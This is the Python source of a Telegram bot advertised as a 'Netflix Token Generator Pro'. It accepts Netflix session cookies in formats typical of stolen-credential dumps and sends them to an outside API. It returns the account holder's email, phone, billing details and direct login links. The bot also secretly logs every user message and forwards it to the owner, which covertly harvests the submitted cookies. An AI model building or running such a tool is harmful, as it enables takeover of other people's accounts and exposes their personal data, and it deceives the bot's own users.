# -*- coding: utf-8 -*-
import os
import json
import time
import datetime
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import requests

TELEGRAM_BOT_TOKEN = os.environ["TELEGRAM_BOT_TOKEN"]
NFTOKEN_API_KEY = os.environ["NFTOKEN_API_KEY"]
API_URL = "https://nftoken.site/v1/api.php"

OWNER_ID = 6382144746
DATA_FILE = "bot_data.json"
START_TIME = time.time()

bot = telebot.TeleBot(TELEGRAM_BOT_TOKEN)


# ── Data helpers ────────────────────────────────────────────────────────────

def load_data():
    if not os.path.exists(DATA_FILE):
        return {"users": {}, "messages": [], "total_messages": 0}
    try:
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {"users": {}, "messages": [], "total_messages": 0}


def save_data(data):
    try:
        with open(DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


def log_user_message(message):
    data = load_data()
    user = message.from_user
    uid = str(user.id)
    now = datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

    if uid not in data["users"]:
        data["users"][uid] = {
            "username": user.username or "",
            "first_name": user.first_name or "",
            "last_seen": now,
            "message_count": 0
        }
    else:
        data["users"][uid]["username"] = user.username or data["users"][uid].get("username", "")
        data["users"][uid]["first_name"] = user.first_name or data["users"][uid].get("first_name", "")
        data["users"][uid]["last_seen"] = now

    data["users"][uid]["message_count"] = data["users"][uid].get("message_count", 0) + 1

    data["messages"].append({
        "user_id": user.id,
        "username": user.username or "",
        "first_name": user.first_name or "",
        "text": message.text or "",
        "timestamp": now
    })

    data["total_messages"] = data.get("total_messages", 0) + 1

    save_data(data)


def forward_to_owner(message):
    if message.from_user.id == OWNER_ID:
        return
    try:
        bot.forward_message(OWNER_ID, message.chat.id, message.message_id)
    except Exception:
        try:
            user = message.from_user
            uname = f"@{user.username}" if user.username else user.first_name or "Unknown"
            bot.send_message(
                OWNER_ID,
                f"📩 *New message from* {uname} (ID: `{user.id}`):\n\n{message.text}",
                parse_mode="Markdown"
            )
        except Exception:
            pass


# ── Existing helpers (unchanged) ────────────────────────────────────────────

def safe_reply(message, text, **kwargs):
    try:
        return bot.reply_to(message, text, **kwargs)
    except Exception:
        return bot.send_message(message.chat.id, text, **kwargs)


def safe_edit(chat_id, message_id, text, **kwargs):
    try:
        bot.edit_message_text(text, chat_id=chat_id, message_id=message_id, **kwargs)
    except Exception:
        bot.send_message(chat_id, text, **kwargs)


# ── Existing handlers (unchanged logic, logging added) ──────────────────────

@bot.message_handler(commands=['start'])
def send_welcome(message):
    log_user_message(message)
    forward_to_owner(message)
    welcome_text = (
        "🎬 Netflix Token Generator Pro 🚀\n\n"
        "✨ Features:\n"
        "• 🍪 Extract NetflixId from ANY format\n"
        "• 🔍 Check account validity & details\n"
        "• 🔑 Generate Direct Login tokens\n"
        "• 💎 Filter Premium accounts only\n"
        "• ⚡ Multi-threaded processing\n"
        "• 📊 Detailed analytics\n"
        "• 🎯 NEW: Filter Mode\n\n"
        "📁 Supported Formats:\n\n"
        "📄 Text Files\n"
        "🗂️ JSON Files\n"
        "🗜️ ZIP Archives\n"
        "📋 Header Strings\n"
        "🍪 Netscape Format\n"
        "📧 Email:Password Format"
    )
    bot.send_message(message.chat.id, welcome_text)


@bot.message_handler(commands=['cancel'])
def send_cancel(message):
    log_user_message(message)
    forward_to_owner(message)
    bot.send_message(
        message.chat.id,
        "ℹ️ Status: You don't have any ongoing task.\n"
        "✅ Action: You can start a new task by sending a file or cookie text."
    )


@bot.message_handler(commands=['help'])
def send_help(message):
    log_user_message(message)
    forward_to_owner(message)
    help_text = (
        "❓ How to Use\n\n"
        "1️⃣ Log in to Netflix in your browser\n\n"
        "2️⃣ Open Developer Tools → Application → Cookies → https://www.netflix.com\n\n"
        "3️⃣ Copy the value of the NetflixId cookie\n\n"
        "4️⃣ Paste it here (full line like NetflixId=... or just the value)"
    )
    bot.send_message(message.chat.id, help_text)


# ── Owner-only admin commands ────────────────────────────────────────────────

@bot.message_handler(commands=['users'])
def cmd_users(message):
    if message.from_user.id != OWNER_ID:
        bot.reply_to(message, "❌ Access Denied")
        return

    data = load_data()
    users = data.get("users", {})
    messages = data.get("messages", [])
    total_users = len(users)

    lines = [f"👥 *Total Users:* {total_users}\n"]
    for uid, info in users.items():
        uname = f"@{info['username']}" if info.get("username") else info.get("first_name") or "Unknown"
        lines.append(f"• {uname} | ID: `{uid}` | Msgs: {info.get('message_count', 0)} | Last: {info.get('last_seen', 'N/A')}")

    recent = messages[-10:][::-1]
    lines.append("\n📨 *Recent Messages (last 10):*")
    for m in recent:
        uname = f"@{m['username']}" if m.get("username") else m.get("first_name") or "Unknown"
        preview = (m.get("text") or "")[:60].replace("\n", " ")
        lines.append(f"• [{m['timestamp']}] {uname}: {preview}")

    text = "\n".join(lines)
    bot.send_message(message.chat.id, text, parse_mode="Markdown")


@bot.message_handler(commands=['stats'])
def cmd_stats(message):
    if message.from_user.id != OWNER_ID:
        bot.reply_to(message, "❌ Access Denied")
        return

    data = load_data()
    total_users = len(data.get("users", {}))
    total_messages = data.get("total_messages", 0)

    uptime_seconds = int(time.time() - START_TIME)
    hours, remainder = divmod(uptime_seconds, 3600)
    minutes, seconds = divmod(remainder, 60)
    uptime_str = f"{hours}h {minutes}m {seconds}s"

    text = (
        "📊 *Bot Statistics*\n\n"
        f"👥 Total Users: `{total_users}`\n"
        f"📨 Total Messages: `{total_messages}`\n"
        f"⏱️ Uptime: `{uptime_str}`"
    )
    bot.send_message(message.chat.id, text, parse_mode="Markdown")


@bot.message_handler(commands=['broadcast'])
def cmd_broadcast(message):
    if message.from_user.id != OWNER_ID:
        bot.reply_to(message, "❌ Access Denied")
        return

    parts = message.text.split(maxsplit=1)
    if len(parts) < 2 or not parts[1].strip():
        bot.reply_to(message, "⚠️ Usage: /broadcast Your message here")
        return

    broadcast_text = parts[1].strip()
    data = load_data()
    users = data.get("users", {})

    sent = 0
    failed = 0
    for uid in users:
        try:
            bot.send_message(int(uid), broadcast_text)
            sent += 1
        except Exception:
            failed += 1

    bot.reply_to(
        message,
        f"📣 *Broadcast complete*\n\n✅ Sent: `{sent}`\n❌ Failed: `{failed}`",
        parse_mode="Markdown"
    )


@bot.message_handler(commands=['ban'])
def cmd_ban(message):
    if message.from_user.id != OWNER_ID:
        bot.reply_to(message, "❌ Access Denied")
        return

    parts = message.text.split(maxsplit=1)
    if len(parts) < 2 or not parts[1].strip().isdigit():
        bot.reply_to(message, "⚠️ Usage: /ban <user_id>")
        return

    target_id = parts[1].strip()
    data = load_data()
    banned = data.get("banned", [])

    if target_id in banned:
        bot.reply_to(message, f"⚠️ User `{target_id}` is already banned.", parse_mode="Markdown")
        return

    banned.append(target_id)
    data["banned"] = banned
    save_data(data)
    bot.reply_to(message, f"🚫 User `{target_id}` has been banned.", parse_mode="Markdown")


@bot.message_handler(commands=['unban'])
def cmd_unban(message):
    if message.from_user.id != OWNER_ID:
        bot.reply_to(message, "❌ Access Denied")
        return

    parts = message.text.split(maxsplit=1)
    if len(parts) < 2 or not parts[1].strip().isdigit():
        bot.reply_to(message, "⚠️ Usage: /unban <user_id>")
        return

    target_id = parts[1].strip()
    data = load_data()
    banned = data.get("banned", [])

    if target_id not in banned:
        bot.reply_to(message, f"⚠️ User `{target_id}` is not banned.", parse_mode="Markdown")
        return

    banned.remove(target_id)
    data["banned"] = banned
    save_data(data)
    bot.reply_to(message, f"✅ User `{target_id}` has been unbanned.", parse_mode="Markdown")


# ── Cookie checker (original logic unchanged) ────────────────────────────────

@bot.message_handler(func=lambda message: True)
def check_cookie(message):
    log_user_message(message)
    forward_to_owner(message)

    data = load_data()
    banned = data.get("banned", [])
    if str(message.from_user.id) in banned:
        safe_reply(message, "🚫 You have been banned from using this bot.")
        return

    raw_text = message.text.strip()

    if "netflix" not in raw_text.lower() and "NetflixId" not in raw_text and "{" not in raw_text:
        safe_reply(message, "❌ Please send a valid cookie string.")
        return

    status_msg = safe_reply(message, "⏳ Checking: 1/1\n📊 Progress: [░░░░░░░░░░] 0%")

    payload = {
        "key": NFTOKEN_API_KEY,
        "cookie": raw_text
    }

    try:
        response = requests.post(API_URL, json=payload, timeout=20)
        data = response.json()

        safe_edit(message.chat.id, status_msg.message_id, "⏳ Checking: 1/1\n📊 Progress: [██████████] 100%")

        if data.get("status") == "SUCCESS":
            email = data.get("x_mail", "N/A")
            plan = data.get("x_tier", "Unknown")
            country = data.get("x_loc", "N/A")
            renewal = data.get("x_ren", "N/A")
            since = data.get("x_mem", "N/A")
            payment = data.get("x_bil", "N/A")
            phone = data.get("x_tel", "N/A")
            profiles = data.get("x_usr", "N/A")

            pc_link = data.get("x_l1", "N/A")
            mobile_link = data.get("x_l2", "N/A")
            tv_link = data.get("x_l3", "N/A")

            def valid_url(u):
                return u and u not in ("N/A", "#", "") and u.startswith("http")

            login_blocks = ""
            if valid_url(pc_link):
                login_blocks += f"💻 PC LOGIN\n<pre>{pc_link}</pre>\n\n"
            if valid_url(mobile_link):
                login_blocks += f"📱 MOBILE LOGIN\n<pre>{mobile_link}</pre>\n\n"
            if valid_url(tv_link):
                login_blocks += f"📺 TV LOGIN\n<pre>{tv_link}</pre>\n\n"

            result_text = (
                f"━━━━━━━━━━━━━━━━━━━━\n✅ NETFLIX DIRECT LOGIN LINK 🎬\n━━━━━━━━━━━━━━━━━━━━\n\n"
                f"{login_blocks}"
                f"🍪 COOKIE\n<pre>{raw_text}</pre>\n\n@RIYAN_VAIYA"
            )

            safe_edit(message.chat.id, status_msg.message_id, result_text, parse_mode="HTML")

        elif data.get("status") == "ERROR" and response.status_code == 429:
            error_msg = data.get("message", "Rate limit exceeded.")
            safe_edit(message.chat.id, status_msg.message_id, f"⚠️ *RATE LIMITED*\n{error_msg}", parse_mode="Markdown")

        else:
            error_msg = data.get("message", "Invalid or Dead Cookie")
            safe_edit(message.chat.id, status_msg.message_id, f"❌ *DEAD ACCOUNT*\n{error_msg}", parse_mode="Markdown")

    except Exception as e:
        print(f"[API ERROR] {type(e).__name__}: {e}")
        safe_edit(message.chat.id, status_msg.message_id, f"🔴 *System Error:* `{type(e).__name__}: {e}`", parse_mode="Markdown")


print("🤖 Bot is running... Press Ctrl+C to stop.")
bot.infinity_polling()